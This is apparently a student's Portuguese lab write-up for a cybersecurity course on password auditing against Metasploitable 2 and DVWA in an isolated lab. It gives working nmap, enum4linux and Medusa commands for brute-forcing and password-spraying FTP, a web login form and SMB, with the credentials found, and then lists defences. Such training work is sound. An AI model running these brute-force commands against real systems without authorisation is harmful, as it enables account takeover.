Auditoria de Senhas com Kali Linux e MedusaProjeto da DIO - Formação em Cibersegurança

Ambiente 100% controlado e isolado. Nunca executar contra sistemas reais sem autorização.

Objetivo Entender como funcionam ataques de força bruta em FTP, Web (DVWA) e SMB, e como se defender deles.

AmbienteAtacante: Kali Linux (VirtualBox)Alvo: Metasploitable 2Aplicação Web: DVWARede: Host-Only (vboxnet0) - rede isoladaFerramentas: Medusa, Nmap, enum4linux

1. Reconhecimento
 
Comandos: ip a / sudo arp-scan --localnet / nmap -sV 192.168.56.101
Resultado: porta 21 FTP, porta 80 DVWA, porta 445 SMB abertas.

2. Wordlists 
 
users.txt: msfadmin, admin, user, ftp, postgres
passwords.txt: msfadmin, password, 123456, admin, ftp, postgres

3. Testes

3.1 FTP

medusa -h 192.168.56.101 -U users.txt -P passwords.txt -M ftp -t 4 -f
Resultado: ACCOUNT FOUND: [ftp] User: msfadmin Password: msfadmin [SUCCESS]

3.2 DVWA - Formulário WebAcessar

http://192.168.56.101/dvwa, login admin / password, colocar Security em Low.
medusa -h 192.168.56.101 -u admin -P passwords.txt -M web-form -m "FORM:/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect" -t 4
Resultado: ACCOUNT FOUND: [web-form] User: admin Password: password [SUCCESS]

3.3 SMB - Password Spraying

enum4linux -U 192.168.56.101
medusa -h 192.168.56.101 -U users.txt -p password -M smbnt -t 4
medusa -h 192.168.56.101 -U users.txt -P passwords.txt -M smbnt -t 4
Resultado: ACCOUNT FOUND: [smbnt] User: msfadmin Password: msfadmin [SUCCESS]
Password Spraying = testar 1 senha comum para muitos usuários. Brute Force = testar muitas senhas para 1 usuário.

4. Mitigação

Senhas fortes com no mínimo 12 caracteres + trocar senhas padrãoMFA (autenticação multifator)Fail2Ban / bloqueio após 5 tentativas falhasDesabilitar FTP anônimo, migrar para SFTPDesabilitar SMBv1, ativar assinatura SMBUsar CAPTCHA, WAF e monitoramento de logs em produção

5. O que Aprendi

Como funciona força bruta na práticaDiferença entre Brute Force e Password SprayingComo usar os módulos do Medusa (-M ftp, -M smbnt, -M web-form)Importância do reconhecimento antes do ataque (Nmap + enum4linux)Que a defesa (MFA + bloqueio + monitoramento) é mais importante que o ataque

Minha Experiência

A parte mais difícil para mim foi entender a funcionalidade e cada comando dentro das máquinas virtuais. No começo eu não sabia para que servia cada comando do Medusa, do Nmap e do enum4linux, e tive que estudar comando por comando para entender o que cada um fazia no laboratório. Com a prática, consegui entender como o reconhecimento, a enumeração e o ataque de força bruta se conectam.

Executado somente em laboratório isolado (VirtualBox Host-Only) com máquinas próprias.
